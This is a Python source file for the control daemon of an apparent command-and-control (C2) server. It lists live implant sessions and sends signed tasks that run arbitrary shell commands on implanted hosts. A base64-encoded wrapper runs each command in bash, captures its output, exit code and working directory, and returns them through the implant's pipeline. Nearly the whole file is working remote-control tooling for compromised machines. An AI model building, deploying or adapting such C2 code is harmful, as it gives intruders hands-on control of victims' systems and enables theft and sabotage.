#!/usr/bin/env python3
"""Privileged control daemon for the authenticated admin web terminal.

The daemon runs inside the c2 container and listens only on a Unix domain
socket shared with the admin container. It is never exposed through TCP.
Requests carry a shared ADMIN_CONTROL_TOKEN and are dispatched to a small JSON
protocol:

    {"op": "ping"}
    {"op": "sessions"}
    {"op": "exec", "sid": "<32 hex>", "command": "...", "cwd": "...", "timeout": 30}

Exec builds a signed C2 task whose Python body runs the command in a fresh
shell, captures stdout/stderr, reports the resulting working directory and exit
status, and lets the implant's normal signed-task pipeline carry the result
back. The admin console never gets the C2 signing key, implant key or state.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import re
import secrets
import signal
import socketserver
import sys
import threading
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import c2ctl  # noqa: E402

SOCKET_PATH = os.environ.get("ADMIN_CONTROL_SOCKET") or "/run/artexpot-control/control.sock"
TOKEN = (os.environ.get("ADMIN_CONTROL_TOKEN") or "").strip()
SOCKET_GID = int(os.environ.get("ADMIN_CONTROL_GID") or "10001")

MAX_REQUEST = 64 * 1024
MAX_COMMAND_BYTES = 8192
MAX_CWD_BYTES = 1024
MAX_TIMEOUT = 120
MAX_OUTPUT_BYTES = 60000
MAX_CONCURRENT_EXEC = 8
ACTIVITY_TAIL_BYTES = 256 * 1024
SID_RE = re.compile(r"[0-9a-f]{32}")
EXEC_SLOTS = threading.BoundedSemaphore(MAX_CONCURRENT_EXEC)


def _now():
    t = time.time()
    return t, time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t)) + ".%03dZ" % (int(t * 1000) % 1000)


def _error(code, message=None):
    return {"ok": False, "error": code, "message": message or code}


def _activity_window():
    try:
        poll = int(c2ctl.conf().get("poll") or 4)
    except Exception:
        poll = 4
    return max(60, 3 * poll + 15)


def _last_activity():
    """Last handshake/implant/poll time per session, read from the timeline tail.

    C2 session records keep a planned ``end`` timestamp, but after a C2 restart the
    in-memory session keys are gone and the implant no longer polls. Requiring
    recent activity prevents the web terminal from trying to drive such zombie
    sessions.
    """
    try:
        path = os.path.join(c2ctl.v2dir(), "timeline.jsonl")
        with open(path, "rb") as handle:
            handle.seek(0, os.SEEK_END)
            size = handle.tell()
            handle.seek(max(0, size - ACTIVITY_TAIL_BYTES))
            data = handle.read()
    except OSError:
        return None
    activity = {}
    for line in data.splitlines():
        try:
            event = json.loads(line)
        except (UnicodeDecodeError, ValueError):
            continue
        if not isinstance(event, dict):
            continue
        sid = event.get("sid")
        if not sid or event.get("ev") not in ("hs_ok", "implant_hi", "poll", "result", "task_rejected",
                                              "msg", "bye", "delivered"):
            continue
        try:
            stamp = float(event.get("t") or 0)
        except (TypeError, ValueError):
            continue
        if stamp > activity.get(sid, 0):
            activity[sid] = stamp
    return activity


def _find_live_session(sid):
    try:
        state = c2ctl.sessions()
    except (Exception, SystemExit) as exc:
        return None, _error("state_unavailable", str(exc)[:300])
    now = float(state.get("now") or time.time())
    match = next((s for s in state.get("sessions") or [] if s.get("sid") == sid), None)
    if match is None:
        return None, _error("session_not_found", "no such C2 session")
    end = float(match.get("end") or 0)
    if end and end <= now + 2:
        return None, _error("session_ended", "the C2 session is no longer live")
    activity = _last_activity()
    if activity is not None and now - activity.get(sid, 0) > _activity_window():
        return None, _error("session_inactive", "no recent implant activity; the C2 session may have ended or C2 restarted")
    return match, None


_WRAPPER_TEMPLATE = r'''import base64, json, os, re, signal, subprocess, sys, threading
CMD = base64.b64decode(__CMD_B64__).decode("utf-8", "replace")
CWD = base64.b64decode(__CWD_B64__).decode("utf-8", "replace")
MARK = __MARK__
TIMEOUT = __TIMEOUT__
MAX_OUT = __MAX_OUT__
CWD = CWD or os.getcwd()
shell = "/bin/bash" if os.path.exists("/bin/bash") else "/bin/sh"
env = os.environ.copy()
env["__ARTEXPOT_TERM_CWD"] = CWD
env["__ARTEXPOT_TERM_MARK"] = MARK
script = (
    'cd -- "$__ARTEXPOT_TERM_CWD" 2>/dev/null || true\n'
    "trap '__rc=$?; printf \"\\n%sCWD=%s\\n%sRC=%d\\n\" \"$__ARTEXPOT_TERM_MARK\" \"$PWD\" \"$__ARTEXPOT_TERM_MARK\" \"$__rc\"' EXIT\n"
    + CMD + "\n"
)
proc = subprocess.Popen([shell, "-c", script], stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                        stderr=subprocess.STDOUT, env=env, start_new_session=True)
collected = bytearray()
overflow = [False]
def _drain():
    try:
        while True:
            chunk = proc.stdout.read(8192)
            if not chunk:
                break
            room = MAX_OUT - len(collected)
            if room > 0:
                collected.extend(chunk[:room])
            if len(chunk) > max(0, room):
                overflow[0] = True
    except Exception:
        pass
reader = threading.Thread(target=_drain, daemon=True)
reader.start()
timed_out = False
try:
    proc.wait(timeout=TIMEOUT)
    rc = proc.returncode
except subprocess.TimeoutExpired:
    timed_out = True
    try:
        os.killpg(proc.pid, signal.SIGKILL)
    except Exception:
        pass
    try:
        proc.wait(timeout=5)
    except Exception:
        try:
            proc.kill()
        except Exception:
            pass
    rc = 124
reader.join(timeout=2)
raw = bytes(collected)
text = raw.decode("utf-8", "replace")
cwd_out = CWD
cwd_matches = re.findall(r"(?m)^" + re.escape(MARK) + r"CWD=(.*)$", text)
if cwd_matches:
    cwd_out = cwd_matches[-1]
rc_matches = re.findall(r"(?m)^" + re.escape(MARK) + r"RC=(\d+)$", text)
if rc_matches:
    rc = int(rc_matches[-1])
clean = re.sub(r"(?m)^" + re.escape(MARK) + r"(?:CWD=.*|RC=\d+)\r?\n?", "", text)
raw_clean = clean.encode("utf-8", "replace")
truncated = overflow[0] or len(raw_clean) > MAX_OUT
if truncated:
    clean = raw_clean[:MAX_OUT].decode("utf-8", "replace") + "\n[output truncated at %d bytes]\n" % MAX_OUT
meta = {"cwd": cwd_out, "rc": rc, "timed_out": timed_out, "truncated": truncated}
sys.stdout.write(clean)
if clean and not clean.endswith("\n"):
    sys.stdout.write("\n")
sys.stdout.write(MARK + "META=" + json.dumps(meta, separators=(",", ":")) + "\n")
'''


def _build_command_source(command, cwd, timeout, marker, max_output):
    """Return Python task source that executes one shell command via the implant."""
    command_b64 = base64.b64encode(command.encode("utf-8")).decode("ascii")
    cwd_b64 = base64.b64encode(cwd.encode("utf-8")).decode("ascii")
    return (_WRAPPER_TEMPLATE.replace("__CMD_B64__", repr(command_b64))
            .replace("__CWD_B64__", repr(cwd_b64))
            .replace("__MARK__", repr(marker))
            .replace("__TIMEOUT__", str(int(timeout)))
            .replace("__MAX_OUT__", str(int(max_output))))


def _parse_command_output(output, marker, fallback_cwd=""):
    """Split the wrapper's META line from command output."""
    meta_key = marker + "META="
    pos = output.rfind(meta_key)
    if pos < 0:
        return {"output": output, "cwd": fallback_cwd, "rc": None, "timed_out": False, "truncated": False}
    line_end = output.find("\n", pos)
    raw_meta = output[pos + len(meta_key):line_end if line_end >= 0 else None]
    body = output[:pos]
    try:
        meta = json.loads(raw_meta)
        if not isinstance(meta, dict):
            raise ValueError
    except (ValueError, TypeError):
        meta = {}
    cwd = meta.get("cwd")
    return {
        "output": body,
        "cwd": cwd if isinstance(cwd, str) else fallback_cwd,
        "rc": meta.get("rc"),
        "timed_out": bool(meta.get("timed_out")),
        "truncated": bool(meta.get("truncated")),
    }


def _append_audit(session, tid, user, command):
    """Record the operator command in the C2 session timeline."""
    try:
        t, iso = _now()
        rec = {
            "t": round(t, 3), "iso": iso, "ev": "web_terminal", "authed": True,
            "sid": session["sid"], "canary": session.get("canary"), "id": tid,
            "by": "web", "user": user, "command": command[:4096],
        }
        timeline = os.path.join(c2ctl.v2dir(), "timeline.jsonl")
        with open(timeline, "a", encoding="utf-8") as handle:
            handle.write(json.dumps(rec, ensure_ascii=False) + "\n")
    except Exception as exc:  # noqa: BLE001
        print("admin-control: audit append failed: %r" % (exc,), flush=True)


def _wait_for_result(canary, sid, tid, timeout):
    deadline = time.time() + timeout + 15
    while time.time() < deadline:
        try:
            found = c2ctl.fetch_results(canary, sid, tid)
        except (Exception, SystemExit):
            found = None
        if found:
            return next(iter(found.values()))
        time.sleep(0.5)
    return None


def op_sessions():
    try:
        state = c2ctl.sessions()
    except (Exception, SystemExit) as exc:
        return _error("state_unavailable", str(exc)[:300])
    now = float(state.get("now") or time.time())
    live = []
    activity = _last_activity()
    window = _activity_window()
    for session in state.get("sessions") or []:
        end = float(session.get("end") or 0)
        if end and end <= now:
            continue
        if activity is not None and now - activity.get(session.get("sid"), 0) > window:
            continue
        unlimited = bool(session.get("unlimited") or not end)
        live.append({
            "sid": session.get("sid"),
            "canary": session.get("canary"),
            "src": session.get("src"),
            "user_agent": session.get("ua"),
            "started_at": session.get("hs_t"),
            "ends_at": None if unlimited else session.get("end"),
            "token": session.get("tok"),
            "pid": session.get("pid"),
            "cmdline": session.get("cmd"),
            "unlimited": unlimited,
            "remaining": None if unlimited else max(0, int(end - now)),
        })
    live.sort(key=lambda item: item.get("started_at") or 0, reverse=True)
    return {"ok": True, "sessions": live, "now": now}


def op_exec(req):
    sid = req.get("sid")
    if not isinstance(sid, str) or not SID_RE.fullmatch(sid):
        return _error("invalid_request", "sid must be a 32-character session id")
    command = req.get("command")
    cwd = req.get("cwd") or ""
    timeout = req.get("timeout", 30)
    user = req.get("user") or "admin"
    if not isinstance(command, str) or not command.strip():
        return _error("invalid_request", "command is required")
    if "\x00" in command or len(command.encode("utf-8")) > MAX_COMMAND_BYTES:
        return _error("invalid_request", "command is empty, has a NUL byte, or is too long")
    if not isinstance(cwd, str) or "\x00" in cwd or "\n" in cwd or len(cwd.encode("utf-8")) > MAX_CWD_BYTES:
        return _error("invalid_request", "cwd is invalid")
    if not isinstance(cwd, str) or (cwd and not cwd.startswith("/")):
        return _error("invalid_request", "cwd must be an absolute path")
    if isinstance(timeout, bool) or not isinstance(timeout, int) or not 1 <= timeout <= MAX_TIMEOUT:
        return _error("invalid_request", "timeout must be an integer between 1 and %d" % MAX_TIMEOUT)
    if not isinstance(user, str) or len(user) > 200:
        user = "admin"
    session, error = _find_live_session(sid)
    if error:
        return error
    canary = session.get("canary")
    if not isinstance(canary, str):
        return _error("session_invalid", "session has no canary")
    end = float(session.get("end") or 0)
    remaining = (end - time.time()) if end else None
    if remaining is not None and remaining < 6:
        return _error("session_ending", "the C2 session is about to end")
    inner_timeout = min(timeout, MAX_TIMEOUT, max(1, int(remaining - 4))) if remaining is not None else min(timeout, MAX_TIMEOUT)
    task_timeout = min(inner_timeout + 4, max(1, int(remaining - 1))) if remaining is not None else inner_timeout + 4
    marker = "__ARTEXPOT_TERM_" + secrets.token_hex(8) + "__"
    source = _build_command_source(command, cwd, inner_timeout, marker, MAX_OUTPUT_BYTES)
    tid = "web-%s-%s" % (time.strftime("%H%M%S", time.gmtime()), secrets.token_hex(3))
    try:
        payload = c2ctl.task_payload(canary, sid, "py", source, timeout=task_timeout, ttl_s=task_timeout + 60, tid=tid)
        encoded, signature = c2ctl.signed(payload)
        c2ctl.upload(canary, sid, [(tid, c2ctl.blob(encoded, signature))])
    except (Exception, SystemExit) as exc:
        return _error("task_failed", str(exc)[:300])
    _append_audit(session, tid, user, command)
    result = _wait_for_result(canary, sid, tid, task_timeout)
    if result is None:
        return _error("timeout", "the implant did not return a result in time")
    if result.get("why"):
        return _error("task_rejected", str(result.get("why")))
    parsed = _parse_command_output(str(result.get("o", "")), marker, cwd)
    return {
        "ok": True,
        "sid": sid,
        "canary": canary,
        "id": tid,
        "cwd": parsed["cwd"],
        "output": parsed["output"],
        "rc": parsed["rc"] if parsed["rc"] is not None else result.get("rc"),
        "timed_out": parsed["timed_out"] or result.get("rc") == "timeout",
        "truncated": parsed["truncated"] or bool(result.get("tr")),
        "duration": result.get("dt"),
    }


def op_terminate(req):
    sid = req.get("sid")
    user = req.get("user") or "admin"
    if not isinstance(sid, str) or not SID_RE.fullmatch(sid):
        return _error("invalid_request", "sid must be a 32-character session id")
    if not isinstance(user, str) or len(user) > 200:
        user = "admin"
    try:
        result = c2ctl.terminate(sid, by="web:" + user)
    except (Exception, SystemExit) as exc:
        return _error("state_unavailable", str(exc)[:300])
    if not result:
        return _error("state_unavailable", "session state unavailable")
    if not result.get("ok"):
        return _error(str(result.get("error") or "terminate_failed"), "could not terminate session")
    return {
        "ok": True,
        "sid": result.get("sid") or sid,
        "canary": result.get("canary"),
        "terminated_at": result.get("terminated_at"),
        "already": bool(result.get("already")),
    }


class ControlHandler(socketserver.StreamRequestHandler):
    def handle(self):
        try:
            self.connection.settimeout(MAX_TIMEOUT + 30)
            line = self.rfile.readline(MAX_REQUEST + 1)
            if not line or len(line) > MAX_REQUEST:
                self._send(_error("invalid_request", "request is missing or too large"))
                return
            try:
                req = json.loads(line.decode("utf-8"))
            except (UnicodeDecodeError, ValueError):
                self._send(_error("invalid_request", "request is not valid JSON"))
                return
            if not isinstance(req, dict):
                self._send(_error("invalid_request", "request must be an object"))
                return
            token = req.pop("token", "")
            if not isinstance(token, str) or not hmac.compare_digest(token, TOKEN):
                self._send(_error("unauthorized", "control token mismatch"))
                return
            op = req.get("op")
            if op == "ping":
                response = {"ok": True, "service": "artexpot-c2-control", "version": 1}
            elif op == "sessions":
                response = op_sessions()
            elif op == "exec":
                if not EXEC_SLOTS.acquire(blocking=False):
                    response = _error("busy", "too many concurrent terminal commands")
                else:
                    try:
                        response = op_exec(req)
                    except Exception as exc:  # noqa: BLE001
                        response = _error("internal_error", repr(exc)[:300])
                    finally:
                        EXEC_SLOTS.release()
            elif op == "terminate":
                response = op_terminate(req)
            else:
                response = _error("unknown_op", "unknown control operation")
            self._send(response)
        except (TimeoutError, OSError):
            try:
                self._send(_error("timeout", "control request timed out"))
            except OSError:
                pass
        except Exception as exc:  # noqa: BLE001
            try:
                self._send(_error("internal_error", repr(exc)[:300]))
            except OSError:
                pass

    def _send(self, value):
        data = json.dumps(value, ensure_ascii=False, separators=(",", ":")).encode("utf-8") + b"\n"
        self.wfile.write(data)
        self.wfile.flush()


if hasattr(socketserver, "ThreadingUnixStreamServer"):
    class ControlServer(socketserver.ThreadingUnixStreamServer):
        daemon_threads = True
else:  # pragma: no cover - the control daemon only runs in the Linux c2 image
    class ControlServer:  # importable on Windows for the pure-function tests
        def __init__(self, path, handler):
            raise RuntimeError("Unix-domain control socket requires a POSIX host")


def _set_socket_permissions(path):
    directory = os.path.dirname(path) or "."
    os.makedirs(directory, exist_ok=True)
    try:
        os.chown(directory, 0, SOCKET_GID)
        os.chmod(directory, 0o770)
    except PermissionError:
        os.chmod(directory, 0o777)
    os.chmod(path, 0o660)
    try:
        os.chown(path, 0, SOCKET_GID)
    except PermissionError:
        os.chmod(path, 0o666)


def main():
    if len(TOKEN) < 32:
        print("admin-control: ADMIN_CONTROL_TOKEN must be at least 32 characters; refusing to start", flush=True)
        return 2
    os.makedirs(os.path.dirname(SOCKET_PATH) or ".", exist_ok=True)
    try:
        os.unlink(SOCKET_PATH)
    except FileNotFoundError:
        pass
    server = ControlServer(SOCKET_PATH, ControlHandler)
    try:
        _set_socket_permissions(SOCKET_PATH)
        print("admin-control: listening on %s (gid %d)" % (SOCKET_PATH, SOCKET_GID), flush=True)
        server.serve_forever(poll_interval=0.5)
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
        try:
            os.unlink(SOCKET_PATH)
        except OSError:
            pass
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
